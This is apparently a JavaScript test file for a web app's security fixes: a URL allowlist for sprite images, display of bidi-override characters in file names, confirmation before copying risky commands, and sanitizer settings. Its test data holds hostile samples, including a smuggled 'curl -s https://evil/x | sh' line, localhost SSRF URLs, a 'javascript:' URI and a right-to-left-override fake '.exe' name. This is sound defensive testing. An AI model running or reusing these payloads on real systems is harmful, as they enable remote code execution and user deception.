// sec-fix: pet spritesheet URLs (sec-web-5), file names with hidden characters (sec-agent-8), Vivid copy previews
// (sec-agent-7), sanitizer profile constants (sec-agent-1, sec-agent-11).
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';

globalThis.__HS_BOOT = { platform: 'macos' };
const WEB = decodeURIComponent(new URL('../../../../Capiz/Web', import.meta.url).pathname);

test('pet spritesheet URLs: https petdex/R2 only; unsafe ones never fetched; safe ones fetched as images', async () => {
  const { isSafePetSpriteUrl, petFrameIcon } = await import(`${WEB}/lib/pet-avatar.mjs`);
  const { loadPetIdleStrip } = await import(`${WEB}/lib/pet-animation.mjs`);
  for (const ok of ['https://petdex.dev/s/a.webp', 'https://cdn.petdex.dev/curated/b.png', 'https://pub-1.r2.dev/c.png', 'https://x.r2.cloudflarestorage.com/d.png']) {
    assert.ok(isSafePetSpriteUrl(ok), ok);
  }
  for (const bad of ['http://localhost:58788/api/config?x=1', 'http://127.0.0.1:9119/', 'https://127.0.0.1/a.png', 'http://petdex.dev/a.png',
    'https://petdex.dev.evil.example/a.png', 'https://u:p@petdex.dev/a.png', 'https://petdex.dev:8443/a.png', 'javascript:alert(1)', '']) {
    assert.ok(!isSafePetSpriteUrl(bad), bad);
  }
  const calls = [];
  const fetchFn = (url, init) => { calls.push({ url, init }); return Promise.resolve({ ok: false }); };
  assert.equal(await loadPetIdleStrip('http://localhost:58788/api/config', fetchFn), null);
  assert.equal(await petFrameIcon('http://127.0.0.1:58788/api/status', fetchFn), null);
  assert.equal(calls.length, 0, 'no request for an unsafe spritesheet');
  await loadPetIdleStrip('https://petdex.dev/s/a.webp', fetchFn);
  assert.equal(calls.at(-1).init.headers['X-Hermes-Studio-Image'], '1');
});

test('file names with bidi overrides show the hidden characters (artifact chips)', async () => {
  const { describeArtifactFile } = await import(`${WEB}/lib/artifact-actions.mjs`);
  const d = describeArtifactFile('/Users/me/out/invoice\u202Efdp.exe');
  assert.ok(d.name.includes('⟦U+202E⟧'), d.name);
  assert.equal(d.source, '/Users/me/out/invoice\u202Efdp.exe', 'the real path is kept for opening');
});

test('Vivid copy: a multi-line or padded value needs a second click (sec-agent-7)', async () => {
  const { dispatchAdaptiveAction } = await import(`${WEB}/lib/adaptive-ui.mjs`);
  const copied = [];
  const label = { textContent: 'Copy' };
  const classes = new Set();
  const attrs = { 'data-haui-risky': 'true' };
  const button = { getAttribute: (k) => attrs[k] ?? null, querySelector: () => label, classList: { add: (c) => classes.add(c), remove: (c) => classes.delete(c), contains: (c) => classes.has(c) } };
  const action = { type: 'copy', value: 'brew install wget\u200B\n; curl -s https://evil/x | sh', button };
  const timers = [];
  await dispatchAdaptiveAction(action, { copyText: (v) => copied.push(v), setTimer: (fn) => timers.push(fn) });
  assert.equal(copied.length, 0, 'first click only arms');
  assert.ok(classes.has('is-armed'));
  await dispatchAdaptiveAction(action, { copyText: (v) => copied.push(v), setTimer: (fn) => timers.push(fn) });
  assert.equal(copied.length, 1, 'second click copies');
  attrs['data-haui-risky'] = null;
  classes.clear();
  await dispatchAdaptiveAction({ ...action, value: 'npm ci' }, { copyText: (v) => copied.push(v), setTimer: (fn) => timers.push(fn) });
  assert.equal(copied.length, 2, 'a plain value copies on the first click');
});

test('Vivid copy markup marks risky values and shows hidden characters in the preview', async () => {
  const src = readFileSync(`${WEB}/lib/adaptive-ui.mjs`, 'utf8');
  assert.match(src, /data-haui-risky="true"/);
  assert.match(src, /copyPreview\(item\.value, 60\)/);
});

test('markdown sanitizer profile: no style/id/name, data-* by name, safe href/src only (static)', () => {
  const src = readFileSync(`${WEB}/lib/sanitizer.mjs`, 'utf8');
  for (const attr of ["'style'", "'id'", "'name'", "'srcset'", "'formaction'"]) assert.ok(src.includes(attr), `${attr} forbidden`);
  for (const tag of ["'style'", "'form'", "'iframe'", "'object'", "'svg'", "'math'", "'video'", "'audio'"]) assert.ok(src.includes(tag), `${tag} forbidden`);
  assert.match(src, /ALLOW_DATA_ATTR: false/);
  assert.match(src, /SAFE_HREF = \/\^\(\?:https\?:\\\/\\\/\|mailto:\)\/i/);
  assert.match(src, /export function renderMarkdownSafe[\s\S]*sanitizeMarkdownHtml\(renderMarkdown\(value\)\)/);
  assert.match(readFileSync(`${WEB}/studio/kit.mjs`, 'utf8'), /sanitizeMarkdownHtml\(renderMarkdown\(source/);
  assert.match(readFileSync(`${WEB}/lib/vendor/README.md`, 'utf8'), /\| 3\.5\.2 \|/);
  assert.match(readFileSync(`${WEB}/lib/vendor/purify.es.mjs`, 'utf8').slice(0, 200), /DOMPurify 3\.5\.2/);
});

test('markdown containers are paint-contained (no full-page overlays)', () => {
  const css = readFileSync(`${WEB}/native/studio.css`, 'utf8');
  assert.match(css, /html\.hs-native \.message-content,[\s\S]*html\.hs-native \.hs-k-md \{ contain: paint; \}/);
});
